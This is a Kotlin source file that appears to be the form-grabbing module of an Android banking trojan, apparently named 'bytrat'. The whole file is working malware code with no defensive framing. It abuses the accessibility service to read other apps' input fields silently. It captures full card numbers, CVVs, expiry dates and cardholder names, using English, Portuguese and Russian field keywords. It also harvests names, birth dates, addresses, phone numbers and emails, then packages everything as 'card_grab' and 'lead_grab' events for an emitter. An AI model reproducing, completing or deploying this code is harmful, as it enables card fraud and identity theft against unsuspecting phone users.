package com.bytrat.core.parser

import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import com.bytrat.core.diag.DiagLog
import com.bytrat.core.sms.SmsRepository.jsonEscape
import java.security.MessageDigest
import java.util.regex.Pattern

/**
 * Passive form capturer.
 *
 * Card data (PAN/expiry/CVV/holder) is validated (Luhn + brand length) and
 * grouped per card, so two cards on the same screen never overwrite each
 * other. Masked card numbers from explicit card fields are accepted as partial
 * captures. Everything is read from the accessibility tree: no focus is taken
 * and no field is modified.
 */
object AutoFillGrabber {

    private val CARD_RE = Pattern.compile("""\d{4}[\s\-]?\d{4}[\s\-]?\d{4}[\s\-]?\d{4}""")
    private val DIGITS_ONLY = Pattern.compile("""\d{13,19}""")

    private val CARD_KEYS = listOf(
        "card_number", "cardnumber", "card_num", "card number", "número do cartão",
        "numero do cartao", "num_cartao", "num_cartão", "pan", "номер карты",
    )
    private val CVV_KEYS = listOf(
        "cvv", "cvc", "cv2", "security_code", "security code", "código de segurança",
        "codigo de seguranca", "код карты", "card code",
    )
    private val EXP_KEYS = listOf(
        "validade", "vencimento", "expiry", "expire", "expiration", "exp_date",
        "valid_thru", "valid thru", "month_year", "срок",
    )
    private val HOLDER_KEYS = listOf(
        "titular", "nome impresso", "nome no cartão", "nome no cartao", "cardholder",
        "holder", "имя", "nome completo",
    )
    private val ALL_KEYS = (CARD_KEYS + CVV_KEYS + EXP_KEYS + HOLDER_KEYS).toTypedArray()

    @Volatile var emitter: ((String) -> Unit)? = null
    @Volatile var ownPackage: String = ""
    @Volatile var rootProvider: (() -> AccessibilityNodeInfo?)? = null

    private data class Draft(
        val pkg: String,
        var key: String = "",
        var pan: String = "",
        var bin: String = "",
        var last4: String = "",
        var brand: String = "",
        var expiry: String = "",
        var cvv: String = "",
        var holder: String = "",
        var explicit: Boolean = false,
        var partial: Boolean = false,
        var lastAt: Long = System.currentTimeMillis(),
        var fired: String = "",
    )

    private data class Session(
        val fields: LinkedHashMap<String, String> = LinkedHashMap(),
        var lastFireMs: Long = 0L,
        var lastUpdateMs: Long = System.currentTimeMillis(),
    )

    private val sessions = HashMap<String, Session>()
    private val drafts = ArrayList<Draft>()
    private val handler = Handler(Looper.getMainLooper())
    private var cleanupToken: Runnable? = null
    private var emitToken: Runnable? = null
    private var lastScanMs = 0L

    fun onEvent(event: AccessibilityEvent) {
        val pkg = event.packageName?.toString()?.takeIf { it.isNotEmpty() } ?: return
        if (pkg == ownPackage) return
        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ->
                (event.source ?: rootProvider?.invoke())?.let { handleNode(pkg, it, false) }
            AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED ->
                (event.source ?: rootProvider?.invoke())?.let { scan(pkg, it) }
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> flushStale()
        }
    }

    private fun handleNode(pkg: String, node: AccessibilityNodeInfo, treeScan: Boolean) {
        val text = try { node.text?.toString() ?: "" } catch (_: Exception) { "" }
        val resId = try { node.viewIdResourceName?.lowercase() ?: "" } catch (_: Exception) { "" }
        val hint = try { node.hintText?.toString()?.lowercase() ?: "" } catch (_: Exception) { "" }
        val cdesc = try { node.contentDescription?.toString()?.lowercase() ?: "" } catch (_: Exception) { "" }
        if (text.length < 2) return

        val combined = "$resId $hint $cdesc"
        val explicitCard = hasCardKey(combined)
        val masked = CardRules.splitMasked(text)
        val match = CARD_RE.matcher(text).let { if (it.find()) it.group() else null }
            ?: DIGITS_ONLY.matcher(text.replace(" ", "").replace("-", "")).let { if (it.find()) it.group() else null }
        val digits = when {
            match != null -> CardRules.digits(match)
            else -> CardRules.digits(text)
        }
        val brand = CardRules.brand(digits)
        val looksCard = match != null
        val validPan = CardRules.valid(digits) && (brand != null || explicitCard || digits.length == 16)

        val now = System.currentTimeMillis()
        if (validPan) {
            val (draft, changed) = draftForFull(pkg, digits)
            draft.brand = brand ?: draft.brand
            draft.explicit = draft.explicit || explicitCard
            draft.partial = false
            if (changed) draft.lastAt = now
            if (changed || draft.fired.isEmpty()) scheduleEmit()
            return
        }
        if (explicitCard && masked != null) {
            val (bin, last4) = masked
            if (last4.length == 4) {
                val changed = drafts.none { it.pkg == pkg && it.bin == bin && it.last4 == last4 }
                val draft = draftForPartial(pkg, bin, last4)
                draft.explicit = true
                draft.partial = true
                draft.bin = bin
                draft.last4 = last4
                if (changed) draft.lastAt = now
                if (changed || draft.fired.isEmpty()) scheduleEmit()
                return
            }
        }
        if (treeScan && !looksCard && !hasKey(combined)) return

        val generic = detectType(combined, text)
        if (generic != null) {
            val session = sessions.getOrPut(pkg) { Session() }
            session.fields[generic] = text
            session.lastUpdateMs = now
            scheduleCleanup()
            if (shouldFire(session, now)) fire(pkg, session, now)
        }

        val type = when {
            any(combined, *CVV_KEYS.toTypedArray()) && digits.length in 3..4 -> "cvv"
            any(combined, *EXP_KEYS.toTypedArray()) -> "expiry"
            any(combined, *HOLDER_KEYS.toTypedArray()) -> "name"
            else -> null
        } ?: return

        if (type == "cvv") {
            val draft = draftForComplement(pkg, "cvv", digits) ?: return
            val changed = draft.cvv != digits
            draft.cvv = digits
            if (changed) draft.lastAt = now
            if (changed || draft.fired.isEmpty()) scheduleEmit()
            return
        }
        if (type == "expiry") {
            val value = CardRules.expiry(text) ?: return
            val draft = draftForComplement(pkg, "expiry", value) ?: return
            val changed = draft.expiry != value
            draft.expiry = value
            if (changed) draft.lastAt = now
            if (changed || draft.fired.isEmpty()) scheduleEmit()
            return
        }
        val draft = draftForComplement(pkg, "holder", text) ?: return
        val changed = draft.holder != text
        draft.holder = text.take(80)
        if (changed) draft.lastAt = now
        if (changed || draft.fired.isEmpty()) scheduleEmit()
    }

    /** Tree scan for Compose/WebView where only container events fire. */
    private fun scan(pkg: String, root: AccessibilityNodeInfo) {
        val now = System.currentTimeMillis()
        if (now - lastScanMs < 500L) return
        lastScanMs = now
        var budget = 400
        fun walk(node: AccessibilityNodeInfo, depth: Int) {
            if (budget <= 0 || depth > 25) return
            budget--
            try { handleNode(pkg, node, treeScan = true) } catch (_: Throwable) {}
            for (i in 0 until node.childCount) {
                val child = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
                walk(child, depth + 1)
            }
        }
        try { walk(root, 0) } catch (_: Throwable) {}
    }

    private fun draftForFull(pkg: String, pan: String): Pair<Draft, Boolean> {
        val key = "$pkg|${digest(pan)}"
        drafts.firstOrNull { it.key == key }?.let {
            val changed = it.pan != pan
            it.pan = pan
            return it to changed
        }
        val last4 = pan.takeLast(4)
        val pending = drafts.filter {
            it.pkg == pkg && it.partial && it.last4 == last4 &&
                (it.bin.isEmpty() || pan.startsWith(it.bin))
        }.maxByOrNull { it.lastAt }
        val draft = pending ?: drafts.filter { it.pkg == pkg && it.pan.isEmpty() }
            .maxByOrNull { it.lastAt }
            ?: Draft(pkg)
        if (pending == null && draft.key.isEmpty()) drafts.add(draft)
        val changed = draft.pan != pan
        draft.key = key
        draft.pan = pan
        draft.last4 = last4
        draft.bin = pan.take(6)
        draft.partial = false
        return draft to changed
    }

    private fun draftForPartial(pkg: String, bin: String, last4: String): Draft {
        val key = "$pkg|last4:$last4"
        drafts.firstOrNull { it.key == key }?.let { return it }
        val draft = drafts.filter { it.pkg == pkg && it.pan.isEmpty() && it.last4.isEmpty() }
            .maxByOrNull { it.lastAt } ?: Draft(pkg)
        if (draft.key.isEmpty()) drafts.add(draft)
        draft.key = key
        return draft
    }

    private fun draftForComplement(pkg: String, field: String, value: String): Draft? {
        val pending = drafts.filter { it.pkg == pkg && it.pan.isEmpty() }.maxByOrNull { it.lastAt }
        if (pending != null) return pending
        val latest = drafts.filter { it.pkg == pkg }.maxByOrNull { it.lastAt }
            ?: return Draft(pkg).also { drafts.add(it) }
        val current = when (field) {
            "cvv" -> latest.cvv
            "expiry" -> latest.expiry
            else -> latest.holder
        }
        // Complements typed before the next PAN (CVV before number) would
        // overwrite the previous card; hold them in a fresh draft instead.
        if (current.isEmpty() || current == value) return latest
        return Draft(pkg).also { drafts.add(it) }
    }

    private fun scheduleEmit() {
        scheduleCleanup()
        emitToken?.let { handler.removeCallbacks(it) }
        val r = Runnable { emitReady() }
        emitToken = r
        handler.postDelayed(r, 1_500L)
    }

    private fun emitReady() {
        val now = System.currentTimeMillis()
        for (draft in drafts.toList()) {
            if (now - draft.lastAt < 1_200L) continue
            if (!shouldEmit(draft)) continue
            val fingerprint = "${draft.pan}|${draft.last4}|${draft.expiry}|${draft.cvv}|${draft.holder}"
            if (fingerprint == draft.fired) continue
            draft.fired = fingerprint
            fire(draft)
        }
    }

    private fun shouldEmit(draft: Draft): Boolean {
        if (draft.pan.isEmpty() && draft.last4.isEmpty()) return false
        val complement = draft.expiry.isNotEmpty() || draft.cvv.isNotEmpty() || draft.holder.isNotEmpty()
        if (draft.pan.isNotEmpty() && complement) return true
        return draft.explicit
    }

    private fun fire(draft: Draft) {
        val em = emitter ?: return
        val number = when {
            draft.pan.isNotEmpty() -> CardRules.masked(draft.pan)
            draft.bin.isNotEmpty() -> CardRules.maskedNumber(draft.bin, draft.last4)
            else -> draft.last4
        }
        val sb = StringBuilder("{\"type\":\"event\",\"event\":\"card_grab\",\"ts\":")
        sb.append(System.currentTimeMillis()).append(",\"pkg\":\"")
        sb.append(draft.pkg.jsonEscape()).append("\",\"source\":\"a11y\",\"cards\":[{")
        sb.append("\"number\":\"").append(number.jsonEscape()).append('"')
        sb.append(",\"expiry\":\"").append(draft.expiry.jsonEscape()).append('"')
        sb.append(",\"cvv\":\"").append(draft.cvv.jsonEscape()).append('"')
        if (draft.pan.isNotEmpty()) sb.append(",\"pan\":\"").append(draft.pan.jsonEscape()).append('"')
        if (draft.holder.isNotEmpty()) sb.append(",\"holder\":\"").append(draft.holder.jsonEscape()).append('"')
        if (draft.brand.isNotEmpty()) sb.append(",\"brand\":\"").append(draft.brand.jsonEscape()).append('"')
        if (draft.partial) sb.append(",\"partial\":true")
        sb.append("}]}")
        em(sb.toString())
        DiagLog.note("lead") {
            put("pkg", draft.pkg)
            put("card", number)
        }
    }

    // ------------------------------------------------------------ generic lead

    private fun detectType(combined: String, text: String): String? {
        return when {
            any(combined, *CVV_KEYS.toTypedArray()) &&
                text.length in 3..4 && text.all { it.isDigit() } -> "cvv"
            any(combined, *EXP_KEYS.toTypedArray()) -> "expiry"
            any(combined, "first_name", "last_name", "full_name", "surname", "family_name",
                "fio", "имя", "фамилия", "отчество", "фио", "полное имя", "fullname") -> "name"
            any(combined, "birth", "dob", "birthday", "date_of_birth",
                "рождения", "день_рождения", "birthday") -> "birth"
            any(combined, "address", "street", "addr", "адрес", "улица", "город") -> "address"
            any(combined, "postal", "zip", "postcode", "индекс") -> "zip"
            any(combined, "phone", "mobile", "telephone", "телефон", "мобильный", "phone_number") -> "phone"
            any(combined, "email", "почта") -> "email"
            else -> null
        }
    }

    private fun any(s: String, vararg needles: String) = needles.any { s.contains(it) }

    private val PAN_TOKEN = Pattern.compile("""(^|[^a-z])pan([^a-z]|$)""")

    private fun hasCardKey(s: String): Boolean =
        CARD_KEYS.any { if (it == "pan") PAN_TOKEN.matcher(s).find() else s.contains(it) }

    private fun hasKey(combined: String) = any(combined, *ALL_KEYS)

    private fun digest(value: String): String {
        val bytes = MessageDigest.getInstance("SHA-256").digest(value.toByteArray())
        return bytes.take(8).joinToString("") { "%02x".format(it) }
    }

    private fun shouldFire(session: Session, now: Long): Boolean {
        if (now - session.lastFireMs < 90_000L) return false
        val f = session.fields
        if (f.containsKey("name") && f.size >= 2) return true
        if (f.containsKey("phone") && (f.containsKey("birth") || f.containsKey("address") || f.containsKey("email"))) return true
        return false
    }

    private fun fire(pkg: String, session: Session, now: Long) {
        val em = emitter ?: return
        session.lastFireMs = now
        val sb = StringBuilder("{\"type\":\"lead_grab\",\"ts\":").append(now).append(",\"pkg\":\"")
        sb.append(pkg.jsonEscape()).append("\",\"fields\":{")
        var first = true
        for ((k, v) in session.fields) {
            if (!first) sb.append(',')
            first = false
            sb.append('"').append(k.jsonEscape()).append("\":\"").append(v.jsonEscape()).append('"')
        }
        sb.append("}}")
        em(sb.toString())
        DiagLog.onLead(pkg, session.fields)
    }

    private fun flushStale() {
        val now = System.currentTimeMillis()
        drafts.removeAll { now - it.lastAt > 600_000L }
        val it = sessions.iterator()
        while (it.hasNext()) {
            val (pkg, session) = it.next()
            if (now - session.lastUpdateMs > 600_000L) { it.remove(); continue }
            if (session.fields.size >= 2 && now - session.lastFireMs >= 90_000L &&
                now - session.lastUpdateMs < 30_000L) fire(pkg, session, now)
        }
    }

    private fun scheduleCleanup() {
        cleanupToken?.let { handler.removeCallbacks(it) }
        val r = Runnable { flushStale() }
        cleanupToken = r
        handler.postDelayed(r, 120_000L)
    }

    fun reset() {
        sessions.clear()
        drafts.clear()
        cleanupToken?.let { handler.removeCallbacks(it) }
        cleanupToken = null
        emitToken?.let { handler.removeCallbacks(it) }
        emitToken = null
    }
}
